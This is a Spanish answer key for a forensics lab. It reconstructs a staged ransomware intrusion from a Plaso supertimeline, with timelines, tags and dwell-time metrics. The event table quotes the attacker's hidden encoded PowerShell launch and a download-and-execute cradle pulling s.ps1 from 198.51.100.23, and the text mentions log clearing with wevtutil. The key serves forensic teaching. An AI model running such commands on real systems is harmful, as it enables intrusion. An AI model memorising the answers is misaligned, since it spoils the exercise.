# Solucionario · Laboratorio 23 (no incluir en lab-23.zip)

**0. Comprobación previa.** `sha256sum -c SHA256SUMS.txt` da OK.
- **La supertimeline:** `L23_supertimeline.csv` tiene **48.529 filas**, del 30/10 al 05/11, con la columna `hostname` para filtrar por equipo. Las filas del correo llevan `-`.
- **Su origen:** son los mismos datos que los volcados de los laboratorios 4 a 20, ahora juntos. Cualquier fila se puede comprobar contra su laboratorio.

**1. pinfo de cada evidencia.**

| Evidencia | Fuente | Plaso | Analizadores | Eventos (.plaso completo) | Advertencias |
| --- | --- | --- | --- | --- | --- |
| EV-01 | `PC-CONTA03_disco.E01` | 20240308 | `win7,webhist` | 4.612.408 (filestat, usnjrnl, mft, winreg, winevtx, srum, Edge…) | 13: colmena `SYSTEM.LOG2` sin firma, `Layout.ini` en Prefetch, 7 OLECF no válidos, 3 entradas MFT con fixup erróneo |
| EV-03 | `FS01_discos.E01` | 20240308 | `win7` | 3.955.771 | 14: **`Security.evtx` vaciado (1102)**, solo hay eventos desde las 02:59:12 del 04/11; una entrada MFT no en uso (`tr.exe` borrado); 12 registros USN ilegibles |
| EV-04 | `DC01_triaje.vhdx` | 20240308 | `win7` | 1.884.015 | 1: un registro corrupto en el canal WinRM |
| EV-05 | `PC-COMER02_triaje.vhdx` | 20240308 | `win7` | 702.336 | 1: **`setupapi.dev.log` en hora local interpretado con `--timezone UTC`** |
| EV-06 | `lferrer_buzon.pst` | 20240308 | `win7` | **0** | 1: **Plaso no tiene analizador de PST** |

- **Total:** unos **11,15 millones** de eventos, que son los «más de once millones» de la historia.
- **Lo que hay que documentar en el informe:**
  - **EV-06:** el correo no lo procesa Plaso. Se añadió al CSV desde el listado del PST (laboratorio 17, 121 mensajes del periodo) y así lo dice el MANIFIESTO.
  - **EV-01:** las colmenas se procesaron con los registros de transacciones ya aplicados (`rla.exe`, laboratorio 7). Sin ese paso, Plaso habría leído colmenas sucias y **faltaría todo el registro del ataque**: la clave Run de las 09:06:02, BAM y el servicio `pmem`.
  - **EV-05:** las 8 filas de `setupapi` están **una hora adelantadas**, porque el fichero guarda hora local (CET) y Plaso se lanzó con `--timezone UTC`. El pendrive Kingston aparece a las 17:22:07 y el del CSIRT a las 16:14:30, cuando fueron las **16:22:07** y las **15:14:30 UTC** (laboratorio 9). Es el error de zona horaria del que avisa el capítulo, y se detecta porque contradice el evento 1006 de `Partition/Diagnostic` del mismo minuto.
  - **El filtro de psort** excluye el ruido (filestat, WinSxS, Windows Update, la caché de Edge fuera de la ventana de la infección) y, por tamaño, el `$J` de EV-01 fuera de dos ventanas. La ausencia de una fila en el CSV no prueba que no exista en el .plaso.

**2. PC-CONTA03, 02/11 09:00:00-09:10:00: 412 filas** (191 de `mft`, 100 de `usnjrnl`, 66 de `chrome_cache`, 30 de `winevtx`, 7 de `esedb/srum`, 5 de `lnk`, 4 del historial de Edge, 3 de `prefetch` y una de cada uno de los siguientes: Run, BAM, Amcache, shell_items de LNK y 2 Jump Lists). Sin el ruido (sondeo del ERP en la caché, ficheros `f_0…` de Edge, SRUM de otras aplicaciones) la cadena queda así:

| Hora | Artefacto (parser) | Hecho |
| --- | --- | --- |
| 09:03:41.402 | Historial de Edge | Visita a `https://atalaya-docs.example/liq/FRA-2026-1187.zip`, tipo LINK (clic en el correo) |
| 09:03:51.870 / 09:03:52.201 | Historial de Edge | Descarga: inicio y fin (2.418 bytes) |
| 09:03:51.881 | `$J` y LNK | `Unconfirmed 512339.crdownload` creado (entrada 214522) |
| 09:03:52.204 | `$J` | Renombrado a `FRA-2026-1187.zip`. `NAMED_DATA_EXTEND` + `STREAM_CHANGE` = **`Zone.Identifier`** |
| 09:04:07.41-09:04:07.55 | Edge (último acceso), LNK `FRA-2026-1187.zip.lnk`, Jump List del Explorador, `$MFT`, `$J` | Lucía abre el ZIP |
| 09:05:18.663 | `$MFT` y `$J` | `Temp1_FRA-2026-1187.zip\FRA-2026-1187.pdf.lnk`: el Explorador extrae el LNK |
| 09:05:20.412 | EVTX 4688 | `powershell.exe -w hidden -ep bypass -enc …` (primer código del atacante) |
| 09:05:20 | Prefetch | `POWERSHELL.EXE`, ejecución anterior (`Previous Last Time Executed`) |
| 09:05:21.011 / 09:05:21.440 | EVTX 400 y 4104 | Motor de PowerShell e `IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.23/s.ps1')` |
| 09:05:23.090 | EVTX 4104 | Contenido de `s.ps1` |
| 09:05:47.100 / 09:05:47 | EVTX 4688 y Prefetch | Segundo PowerShell |
| 09:05:47.981 | `$MFT` (SI y FN) y `$J` | Carpeta `C:\ProgramData\EdgeUpdate` |
| 09:05:48.120 | `$MFT` (**solo `$FILE_NAME`**) y `$J` | `msedgeupdate.exe` creado (entrada 214533) |
| 09:05:49.331 | `$J` `BASIC_INFO_CHANGE` y `$MFT` SI «Metadata Modification» | **Timestomping**: el `SetCreationTime…` de `s.ps1` |
| 09:05:58.066 / 09:05:58 | EVTX 4688 y Prefetch | `msedgeupdate.exe` en ejecución (PID 3288) |
| 09:06:02.076 | Registro (Run) | `EdgeUpdateCore` = `"C:\ProgramData\EdgeUpdate\msedgeupdate.exe"` |
| 09:06:03.440 | BAM | Última ejecución de `powershell.exe` |
| 09:06:08.330 | `$J` | `MSEDGEUPDATE.EXE-7C2E91B4.pf` creado |
| 09:06:14.662 | Amcache | Entrada de `msedgeupdate.exe` (SHA-1 H-01) |

- **Lecciones:**
  - las fechas `$STANDARD_INFORMATION` de `msedgeupdate.exe` (2023-06-14) **no aparecen** en la ventana, ni en el CSV, porque el filtro de fechas las deja fuera. Solo la fila `$FILE_NAME` delata la creación real. Un filtro de fechas también filtra las pruebas del timestomping;
  - **no hay ninguna fila de SRUM con 198.51.100.23** (ver la nota para el autor): SRUM no guarda direcciones y su muestra de 09:00-10:00 se escribe a las **10:02**. La primera fila de SRUM con `msedgeupdate.exe` es de las 10:02:00.

**3. FS01 (y DC01), 03/11 01:10-01:50** (161 filas, sin el Security de FS01, que se vació el 04/11):
- **01:08:14-01:11:23 (DC01):** 4776 fallidos contra `administrador` desde PC-CONTA03 (los últimos de la serie).
- **01:12:29-01:12:35:** DC01 emite TGT y TGS de `adm-jsoler` (4768/4769 hacia `FS01$`).
- **En FS01** (RdpCoreTS, RemoteConnectionManager y LocalSessionManager):
  - 131 desde **10.10.20.53:60765** (01:12:30.90);
  - 1149 de `adm-jsoler` (01:12:31.55);
  - **21 y 22** de inicio de sesión y shell (01:12:33.09 y 01:12:34.44).
- **01:13:58-01:29:12 (FS01, registro de adm-jsoler):** UserAssist, ShellBags de `D:\Compartido` → `Ediciones` → `Atalaya…` (01:16:37) → `Planificacion` → `Administracion` → `Nominas` → `Bancos` → `Clientes`; TypedPaths a las 01:16:37 y WordWheelQuery (`atalaya`, 01:24:16); RecentDocs y **RunMRU `cmd`** a las 01:29:12.
- **01:31:09-01:31:25 (DC01):** inicios de sesión de red de adm-jsoler y **4720/4722/4724/4738 `soporte.ti`** y **4728** (Domain Admins).
- **01:38:22 (FS01 `$J`):** `C:\ProgramData\SysHealth\health.exe` creado. **01:38:45 TaskScheduler 106** (`SysHealthCheck` registrada por adm-jsoler), **110/100/129/200 a las 01:39:02** y Amcache `health.exe` a las 01:39:03.
- **01:43:51 (FS01 `$J`):** `C:\Windows\Temp\PsExec64.exe` creado. Amcache 01:44:09.66 y **EulaAccepted 01:44:10.09**.
- **01:44:11-01:44:13 (DC01):** 4624 de red, `IPC$`/`svcctl` (5140/5145), **4697 y 7045 `PSEXESVC`**, la clave del servicio (borrada y recuperada) y 7036.
- **01:47:30 (DC01):** **4697 y 7045 `WinDefendSync`** (`C:\Windows\Temp\wds.exe`, automático, LocalSystem) y su clave de servicio.
- **Comparación con los capítulos 13, 18 y 19:** coincide todo al segundo.
  - **Lo que la supertimeline no tiene:** los 4624 tipo 10, 4698, 4779 y 4647 de FS01. Están en el Security vaciado y solo se recuperan con el carving del laboratorio 20, que no es parte de Plaso.
  - **Lo que tiene y era fácil pasar por alto:** el orden **tarea antes que PsExec**. La persistencia en FS01 se preparó antes de saltar a DC01.

**4. FS01, 04/11 02:58:45-02:59:15.**
- **El fichero:** **sí está.** `C:\Windows\Temp\~df71a2.tmp`, **entrada 94478-1**:
  - `FILE_CREATE` a las **02:58:50.103**, `DATA_EXTEND` hasta las 02:58:51.004 y `FILE_DELETE|CLOSE` a las **02:59:05.771**;
  - el `$LogFile` del laboratorio 5 añade atributos **Hidden|Temporary** y **18.432 bytes** en 5 clústeres;
  - a su alrededor: `tr.exe` se borra a las 02:58:44.61 (entrada 94477) y el 4104 de `wevtutil cl Security; wevtutil cl System` llega a las 02:59:12.05, seguido del 1102 (02:59:12.33) y el 104 (02:59:12.66).
- **Qué se puede afirmar:**
  - existió durante 15,7 s, oculto y temporal, en `C:\Windows\Temp`;
  - se creó **después** de que `tr.exe` se borrara (no lo creó `tr.exe` en ejecución) y antes del vaciado de los registros;
  - su número de entrada es el siguiente al de `tr.exe`, así que reutilizó la siguiente entrada libre.
- **Qué no se puede afirmar:**
  - **su contenido:** borrado, sin copia en VSS (FS01 no tiene instantáneas de esa hora) y sin rastro en el carving;
  - **qué proceso lo creó:** no hay 4688 porque el Security se vació 7 s después, y FS01 no tiene Prefetch;
  - **su relación con el atacante:** es probable por el momento, pero **no está demostrada**.
- **Al informe, como hallazgo abierto:** «Fichero temporal oculto de 18.432 bytes, creado y borrado en `C:\Windows\Temp` de FS01 entre las 02:58:50 y las 02:59:05 UTC del 04/11, durante la fase de limpieza. Contenido y origen desconocidos.»

**5. El periodo sin actividad del atacante.**
- **Último hecho del atacante el 02/11:** `C:\Users\Public\Music\nc64.exe` creado a las **10:22:04** (`$MFT`).
- **Primer hecho del 03/11:** el primer 4776 fallido contra `administrador` en DC01, a las **01:08:14**.
- **Duración:** **14 h 46 min 10 s**.
- **Qué hay en medio** (2.803 filas de PC-CONTA03): el trabajo normal de Lucía hasta su bloqueo de la tarde (Excel, Outlook, Edge, ERP), la tarea legítima de Kyocera (14:10), las muestras horarias de SRUM y las ejecuciones de `BACKGROUNDTASKHOST`. Del implante solo están sus **latidos** en SRUM (`msedgeupdate.exe` en todas las horas): estaba vivo pero nadie lo manejaba.
- **Hipótesis:**
  1. **Descifrado del hash fuera de la red**, como dice el capítulo. Es compatible, pero el laboratorio 22 muestra que la contraseña caía en minutos (DCC2) o segundos (NT). El descifrado **no necesita** 15 horas.
  2. **Espera deliberada a la madrugada:** la actividad se reanuda a la 01:08 UTC (02:08 locales), con la oficina vacía y sin nadie que vigile. Encaja con todo lo demás: RDP, exfiltración y cifrado, todo de madrugada.
  3. **Disponibilidad del operador** u otra víctima atendida en paralelo (el ISAC confirma cuatro empresas en la misma semana).
- **Al informe:** «periodo sin actividad interactiva del atacante, compatible con el tratamiento fuera de línea de las credenciales robadas y con la espera a horario nocturno». Las dos cosas, sin elegir una.

**6. Etiquetado.** Solución orientativa, unas 120 filas tras quitar duplicados de un mismo hecho:

| Etiqueta | Filas clave (equipo) |
| --- | --- |
| `preparacion` | 4624 tipo 10 de adm-jsoler 30/10 12:10:33 y 4779 12:41:02 (PC-CONTA03) |
| `acceso_inicial` | Correo 08:41:17 (EV-06), visita, descarga, ZIP, LNK (02/11 09:03-09:05) |
| `ejecucion` / `persistencia` | 4688, 400 y 4104 de PowerShell; `msedgeupdate.exe` en `$MFT`/`$J`; `BASIC_INFO_CHANGE`; Run 09:06:02 |
| `descubrimiento` | 4688 de whoami, net y nltest 09:20-09:41 |
| `credenciales` | dllhost y rundll32 10:15:31-10:15:33; `l.dmp` en `$MFT`; 4776 de DC01 01:08-01:11 |
| `movimiento_lateral` | RDP a FS01 01:12; PsExec y PSEXESVC 01:43-01:44; WinRM 04/11 02:30-02:35 |
| `persistencia` | 4720/4728 `soporte.ti`; `SysHealthCheck` 106/110; `WinDefendSync` 7045 |
| `exfiltracion` | 4688 de `rcl.exe` 02:05:41 y 03:02:17; Prefetch `RCL.EXE`; SRUM 02h-03h; BAM 03:40:09 |
| `impacto` | Despliegue 02:30:05-02:35:48; renombrados `.tinta` en el `$J` de FS01 D: (02:31:40-02:57:58) y de PC-CONTA03 (02:33:44-02:39:17); `tr.exe` borrado 02:58:44 |
| `evasion` | `~df71a2.tmp`; 4104 `wevtutil`; 1102/104 02:59:12 |
| `colateral` | USB de PC-COMER02 el 03/11 16:22-16:49 (sin relación) |
| `respuesta` | CSIRT del 04/11: 11:15 estado previo, `pmem` 11:20, KAPE 11:36, apagado 11:56 |

**7. Métricas** (defínelas siempre así, con su evento de inicio y de fin):
- **Tiempo hasta el cifrado:** **41 h 25 min 47 s**.
  - Inicio: 4688 de `powershell.exe -enc` en PC-CONTA03, **02/11 09:05:20.412**.
  - Fin: 4104 de FS01 con `Start-Process C:\Windows\Temp\tr.exe`, **04/11 02:31:08.053**.
  - Si el fin es el primer renombrado `.tinta` en FS01 (02:31:40.12), son 41 h 26 min 19,7 s.
- **Tiempo hasta el administrador del dominio:** **16 h 07 min 13 s**.
  - Inicio: el mismo.
  - Fin: inicio de sesión RDP con `adm-jsoler` en FS01. Es el evento 21 de LocalSessionManager, **03/11 01:12:33.087** (el 4624 tipo 10 recuperado en el laboratorio 20 es de las 01:12:33.01).
  - **Alternativa:** si se define como el primer uso de la credencial (el TGT de DC01, 4768 de las 01:12:29.77), son **16 h 07 min 09 s**. Por eso hay que escribir la definición.
- **Ventana de exfiltración:** **1 h 34 min 28 s**.
  - Del 4688 y el Prefetch de `rcl.exe` (**03/11 02:05:41**) a su última ejecución en BAM (**03:40:09**).
  - Volumen: **≈4,70 GB** enviados (SRUM: 2.612.448.113 + 2.091.330.872 bytes) hacia 203.0.113.77.
- **Tiempo de permanencia hasta la detección:** **43 h 09 min 40 s**.
  - Inicio: el mismo.
  - Fin: primer síntoma registrado, el sistema de rutas sin hojas de carga (04/11 **04:15**, registro de actuaciones del laboratorio 1).
- **Hasta la contención:**
  - FS01 aislado a las **08:20** (47 h 14 min 40 s);
  - PC-CONTA03 aislado a las **09:00** (47 h 54 min 40 s).
- **Desde la preparación** (sesión olvidada del 30/10 12:10:33) el riesgo existía 4 días y 21 h antes del primer código. No es tiempo de permanencia del atacante y no se debe sumar.

**8. Timesketch (opcional).** Diez hitos para el relato:
1. Correo, 02/11 08:41:17.
2. Clic y LNK, 09:03:41-09:05:20.
3. Implante y Run, 09:05:58-09:06:02.
4. Volcado de LSASS, 10:15:33.
5. RDP a FS01 con adm-jsoler, 03/11 01:12:33.
6. `soporte.ti` en Domain Admins, 01:31:25.
7. PsExec a DC01 y `WinDefendSync`, 01:44-01:47.
8. Exfiltración, 02:05:41-03:40:09.
9. Despliegue y cifrado, 04/11 02:30:05-02:58:44.
10. Borrado de los registros, 02:59:12.

**Para profundizar (respuesta esperada).**
- **Tamaño y tiempo:** un triaje de KAPE procesa en minutos y da cientos de miles de eventos. La imagen completa tarda horas y da millones.
- **Lo que pierde la supertimeline dirigida:**
  - todo lo que no está en los targets, como ficheros de usuario sueltos, herramientas en rutas raras sin rastro de ejecución, o datos en particiones o volúmenes no montados;
  - las marcas de tiempo `filestat` de todo el disco, fundamentales para ver un fichero dejado en `C:\Users\Public\Music`;
  - las instantáneas (VSS) y el espacio no asignado.
- **Lo que gana:** velocidad para las primeras horas.
- **Lo razonable:** las dos cosas a la vez.
